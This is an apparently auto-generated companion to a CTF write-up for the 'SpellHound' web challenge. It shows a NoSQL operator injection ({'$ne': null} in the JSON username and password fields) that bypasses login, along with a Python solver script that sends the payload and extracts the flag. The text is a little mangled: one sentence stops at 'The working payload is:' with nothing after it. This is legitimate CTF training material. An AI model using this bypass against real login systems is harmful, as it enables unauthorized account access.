# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5EC1F19E8BA04DB`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/spellhound_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/spellhound_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Challenge: SpellHound Category: Web Difficulty: Very Easy Target: http://ctf.vulnbydefault.com:27299

## Concept

The login page explicitly hints that the portal accepts JSON. When the /login endpoint receives JSON, it does not enforce plain string values for username and password. That allows a NoSQL-style operator payload instead of normal credentials. The working payload is: This authenticates successfully and the returned homepage includes the flag in the welcome banner.

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability
- Flag
- Solver Script
- Run

## Tools

python, strings, file

## Phases

### analysis: Vulnerability

The login page explicitly hints that the portal accepts JSON. When the /login endpoint receives JSON, it does not enforce plain string values for username and password. That allows a NoSQL-style operator payload instead of normal credentials. The working payload is: This authenticates successfully and the returned homepage includes the flag in the welcome banner.

Documented artifact:
{
  "username": {"$ne": null},
  "password": {"$ne": null}
}

**Expected:** returned homepage includes the flag in the welcome banner.

### flag_recovery: Flag

Perform the documented Flag step.

**Expected:** <REDACTED_FLAG>

### exploitation: Solver Script

File: solve_spellhound.py

```python
import re
import sys

import requests

def main() -> int:
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://ctf.vulnbydefault.com:27299"
    session = requests.Session()

    payload = {
        "username": {"$ne": None},
        "password": {"$ne": None},
    }

    login_response = session.post(f"{base_url}/login", json=payload, allow_redirects=False, timeout=15)
    if login_response.status_code not in (302, 303) or login_response.headers.get("Location") != "/":
        print(f"Unexpected login response: {login_response.status_code}")
        print(login_response.text)
        return 1

    home_response = session.get(f"{base_url}/", timeout=15)
    match = re.search(r"VBD\{[^}]+\}", home_response.text)
    if not match:
        print("Flag not found in homepage response")
        print(home_response.text)
        return 2

    print(match.group(0))
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
```

### analysis: Run

Perform the documented Run step.

```bash
py -3.10 .\solve_spellhound.py http://ctf.vulnbydefault.com:27299
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/spellhound_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/spellhound_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
